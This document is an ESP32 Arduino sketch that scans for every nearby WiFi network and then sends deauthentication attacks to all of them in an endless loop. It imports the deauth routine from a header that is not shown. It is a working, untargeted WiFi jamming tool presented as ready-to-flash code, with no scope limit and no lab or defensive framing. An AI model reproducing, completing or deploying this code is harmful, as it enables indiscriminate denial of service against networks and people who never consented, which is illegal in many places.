#include <WiFi.h>
#include <esp_wifi.h>
#include <iostream>
#include <string>
#include <utility>
#include <vector>
#include "wifi-deauth.h"

std::vector<std::pair<std::uint8_t*, int32_t>> networks;

void setup() {
  Serial.begin(115200);
  delay(500);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();

  delay(500);

  int n = 0;
  do {
    n = WiFi.scanNetworks();
  } while (n <= 0);

  for (int i = 0; i < n; i++) {
    uint8_t* bssid = WiFi.BSSID(i);
    int32_t channel = WiFi.channel(i);

    networks.emplace_back(bssid, channel);
  }
  
  Serial.println("Found networks: ");
  for (const auto& [bssid, channel] : networks) {
    Serial.println(macToString(bssid));
  }
}

void loop() {
  for (const auto& [bssid, channel] : networks) {
    deauth(bssid, channel);
  }
}

String macToString(const uint8_t* mac) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return String(buf);
}
